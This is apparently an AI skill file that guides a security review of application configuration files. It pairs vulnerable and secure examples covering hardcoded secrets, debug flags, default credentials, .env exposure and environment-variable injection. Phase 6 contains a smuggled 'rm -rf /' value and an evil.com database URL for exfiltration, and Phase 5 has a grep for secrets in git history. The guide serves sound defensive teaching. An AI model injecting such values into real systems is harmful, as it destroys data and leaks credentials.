---
name: configuration-file-review
description: >
  Review application configuration files for security issues including hardcoded
  secrets, debug flags in production, insecure defaults, database connection strings,
  API keys in environment files, .env exposure, and config injection via environment
  variables. Use when reviewing application configuration files for security issues.
---

# Configuration File Security Source Code Review

## Purpose

Systematically review application configuration files, environment variable handling, and settings management code to identify hardcoded secrets, debug mode left enabled, insecure default values, exposed sensitive files, and configuration injection vulnerabilities that enable unauthorized access or information disclosure.

## Prerequisites

- Access to application configuration files and settings code
- Understanding of the application's configuration hierarchy (defaults, env, files, CLI args)
- Knowledge of the deployment environment (development, staging, production)
- Familiarity with the framework's configuration system (Django settings, Spring properties, etc.)

## Core Workflow

### Phase 1: Inventory All Configuration Sources

Locate every configuration file and mechanism:

- Application config files: `config.json`, `settings.py`, `application.yml`, `appsettings.json`
- Environment files: `.env`, `.env.production`, `.env.local`
- Infrastructure config: `docker-compose.yml`, `terraform.tfvars`, `ansible/group_vars`
- CI/CD config: `.github/workflows/`, `.gitlab-ci.yml`, `Jenkinsfile`
- Web server config: `nginx.conf`, `apache.conf`, `.htaccess`
- Framework-specific: `web.config`, `wp-config.php`, `database.yml`

Search for: `config`, `settings`, `env`, `secret`, `password`, `apikey`, `connection`, `database`, `credentials`, `token`.

### Phase 2: Hardcoded Secret Detection

Scan for credentials embedded in configuration and source files:

**Vulnerable: Database credentials in config file**
```python
# settings.py - VULNERABLE
DATABASES = {
    'default': {
        'ENGINE': 'django.db.backends.postgresql',
        'HOST': 'db.example.com',
        'NAME': 'production_db',
        'USER': 'admin',
        'PASSWORD': 'P@ssw0rd!2024',  # Hardcoded password
    }
}
```

**Vulnerable: API keys in JavaScript config**
```javascript
// config.js - VULNERABLE
module.exports = {
  google: {
    mapsApiKey: 'AIzaSyB-1234567890abcdefghijk',  // Hardcoded
    clientSecret: 'GOCSPX-abcdef123456'             // Hardcoded
  },
  stripe: {
    secretKey: 'sk_live_51234567890abcdef'          // Live secret key!
  }
};
```

**Vulnerable: Secrets in docker-compose.yml**
```yaml
# docker-compose.yml - VULNERABLE
services:
  db:
    image: postgres:15
    environment:
      POSTGRES_PASSWORD: supersecretpassword  # Hardcoded
      POSTGRES_USER: admin
  app:
    environment:
      JWT_SECRET: my-jwt-secret-key  # Hardcoded, weak
      REDIS_URL: redis://:password123@redis:6379  # Password in URL
```

**Secure: Environment-based secrets**
```python
# settings.py - SECURE
import os

DATABASES = {
    'default': {
        'ENGINE': 'django.db.backends.postgresql',
        'HOST': os.environ['DB_HOST'],
        'NAME': os.environ['DB_NAME'],
        'USER': os.environ['DB_USER'],
        'PASSWORD': os.environ['DB_PASSWORD'],
    }
}

SECRET_KEY = os.environ['DJANGO_SECRET_KEY']
```

```yaml
# docker-compose.yml - SECURE
services:
  db:
    image: postgres:15
    env_file: .env  # .env not committed to git
    environment:
      POSTGRES_PASSWORD: ${DB_PASSWORD}  # From environment
```

### Phase 3: Debug and Development Flags Review

Check for debug settings that should not be in production:

**Vulnerable: Debug mode enabled**
```python
# Django - VULNERABLE
DEBUG = True  # Exposes stack traces, SQL queries, template paths
TEMPLATE_DEBUG = True
ALLOWED_HOSTS = ['*']  # Accepts any host header
```

**Vulnerable: Verbose error pages in production**
```yaml
# application.yml (Spring Boot) - VULNERABLE
server:
  error:
    include-stacktrace: always
    include-message: always
    include-binding-errors: always

spring:
  jpa:
    show-sql: true  # SQL queries in logs
  devtools:
    enabled: true   # Dev tools in production
```

**Vulnerable: Debug endpoints left enabled**
```javascript
// Express - VULNERABLE
if (process.env.NODE_ENV !== 'production') {
  // BUT: NODE_ENV might not be set in production!
  app.use('/debug', debugRouter);
  app.use('/swagger', swaggerUi);
}
// Without explicitly setting NODE_ENV, debug routes are accessible
```

**Secure: Explicit production checks**
```python
# Django - SECURE
import os

DEBUG = os.environ.get('DJANGO_DEBUG', 'false').lower() == 'true'
ALLOWED_HOSTS = os.environ.get('ALLOWED_HOSTS', '').split(',')

if not DEBUG:
    # Production-only security settings
    SECURE_SSL_REDIRECT = True
    SECURE_HSTS_SECONDS = 31536000
    SESSION_COOKIE_SECURE = True
    CSRF_COOKIE_SECURE = True
```

### Phase 4: Insecure Default Values Review

Examine default configuration values:

**Vulnerable: Default secret keys**
```python
# VULNERABLE - Django default or example secret key
SECRET_KEY = 'django-insecure-abcdefghijklmnop'
# Or the example from docs:
SECRET_KEY = 'your-secret-key-here'
```

**Vulnerable: Default database credentials**
```yaml
# VULNERABLE - default credentials in Helm chart values
database:
  host: postgres
  user: postgres      # Default user
  password: postgres  # Default password
  name: app
```

**Vulnerable: Insecure session configuration**
```javascript
// Express session - VULNERABLE defaults
app.use(session({
  secret: 'keyboard cat',  // Default from docs
  resave: false,
  saveUninitialized: true,  // Creates sessions for unauthenticated users
  cookie: {
    // Missing: secure, httpOnly, sameSite, maxAge
  }
}));
```

**Secure: Hardened session configuration**
```javascript
// Express session - SECURE
app.use(session({
  secret: process.env.SESSION_SECRET,
  resave: false,
  saveUninitialized: false,
  cookie: {
    secure: true,
    httpOnly: true,
    sameSite: 'strict',
    maxAge: 3600000,  // 1 hour
    domain: '.example.com'
  },
  store: new RedisStore({ client: redisClient })
}));
```

### Phase 5: .env File Exposure Review

Check for .env file leakage:

**Vulnerable: .env not in .gitignore**
```gitignore
# .gitignore - MISSING .env exclusion
node_modules/
dist/
*.log
# .env is NOT listed - committed to git with secrets
```

**Vulnerable: .env served by web server**
```
public/
  .env           # Web-accessible at /.env
  index.html
```

**Secure: Comprehensive .env gitignore and verification**
```gitignore
# .gitignore - SECURE
.env
.env.*
!.env.example   # Example file with placeholder values is OK
```

```bash
# Check git history for accidentally committed secrets
git log --all --full-history -- "*.env" ".env*"
git log --all -p -- "*.env" | grep -i "password\|secret\|key\|token"
```

### Phase 6: Configuration Injection via Environment Variables

Review how environment variables are consumed:

**Vulnerable: Environment variable used in shell command**
```python
# VULNERABLE - env var in shell command
import os
import subprocess

DB_HOST = os.environ.get('DB_HOST', 'localhost')
subprocess.run(f'pg_dump -h {DB_HOST} mydb > backup.sql', shell=True)
# Attacker sets DB_HOST="localhost; rm -rf /" 
```

**Vulnerable: Environment variable used in template**
```python
# VULNERABLE - env var used in SQL connection without validation
CONN_STRING = os.environ.get('DATABASE_URL')
# If DATABASE_URL = "postgres://user:pass@evil.com/db" data exfiltrated
# No validation of host against expected values
```

**Secure: Validated environment variable consumption**
```python
# SECURE - validate environment variables
import os
import re

def get_validated_env(name, pattern, default=None):
    value = os.environ.get(name, default)
    if value is None:
        raise ValueError(f"Required environment variable {name} not set")
    if not re.match(pattern, value):
        raise ValueError(f"Environment variable {name} has invalid format")
    return value

DB_HOST = get_validated_env('DB_HOST', r'^[a-zA-Z0-9._-]+$')
DB_PORT = int(get_validated_env('DB_PORT', r'^\d+$', '5432'))
DB_NAME = get_validated_env('DB_NAME', r'^[a-zA-Z0-9_]+$')
```

### Phase 7: Configuration File Access Control Review

Examine who can read/modify configuration:

**Vulnerable: Config files with world-readable permissions**
```bash
# VULNERABLE - anyone on the system can read secrets
-rw-r--r-- 1 app app 1024 config/production.json  # Contains secrets
```

**Vulnerable: Config endpoint exposed**
```javascript
// VULNERABLE - config dump endpoint
app.get('/admin/config', (req, res) => {
  res.json(require('./config'));  // Dumps all config including secrets
});
```

**Secure: Restricted permissions and secrets manager**
```bash
# SECURE - owner-only read permissions on sensitive files
-rw------- 1 app app 1024 config/production.json
```

Use a secrets manager (AWS Secrets Manager, HashiCorp Vault) instead of config files for production credentials wherever possible.

## Quick Reference

| Finding | Severity | Pattern |
|---------|----------|---------|
| Hardcoded passwords/API keys | Critical | Credential strings in config files |
| .env committed to git | Critical | .env in git history with real secrets |
| Debug mode in production | High | `DEBUG = True`, `show-sql: true` |
| Default secret keys | Critical | Django/Flask default or example SECRET_KEY |
| .env served by web server | Critical | .env in web-accessible directory |
| Default database credentials | High | `postgres/postgres`, `root/root` |
| Missing .env in .gitignore | High | .env or .env.* not excluded |
| Insecure session defaults | Medium | Missing secure/httpOnly/sameSite on cookies |
| Config dump endpoint | High | Endpoint exposing full configuration |
| Env var used in shell command | High | Unvalidated env var in subprocess |
| ALLOWED_HOSTS = ['*'] | Medium | Accept any Host header |

## Constraints

- Git history may contain previously committed secrets even if current files are clean -- check full history
- Environment variables are visible in `/proc/<pid>/environ` on Linux and may appear in crash dumps
- Configuration hierarchy must be understood: later sources may override security settings from earlier ones
- .env files must never be deployed to production file systems accessible by the web server
- Secrets managers (AWS Secrets Manager, HashiCorp Vault) are preferred over environment variables for production
- Configuration validation should fail fast at startup rather than at runtime when a bad value is first used
- Debug flags should default to disabled (false) and require explicit opt-in
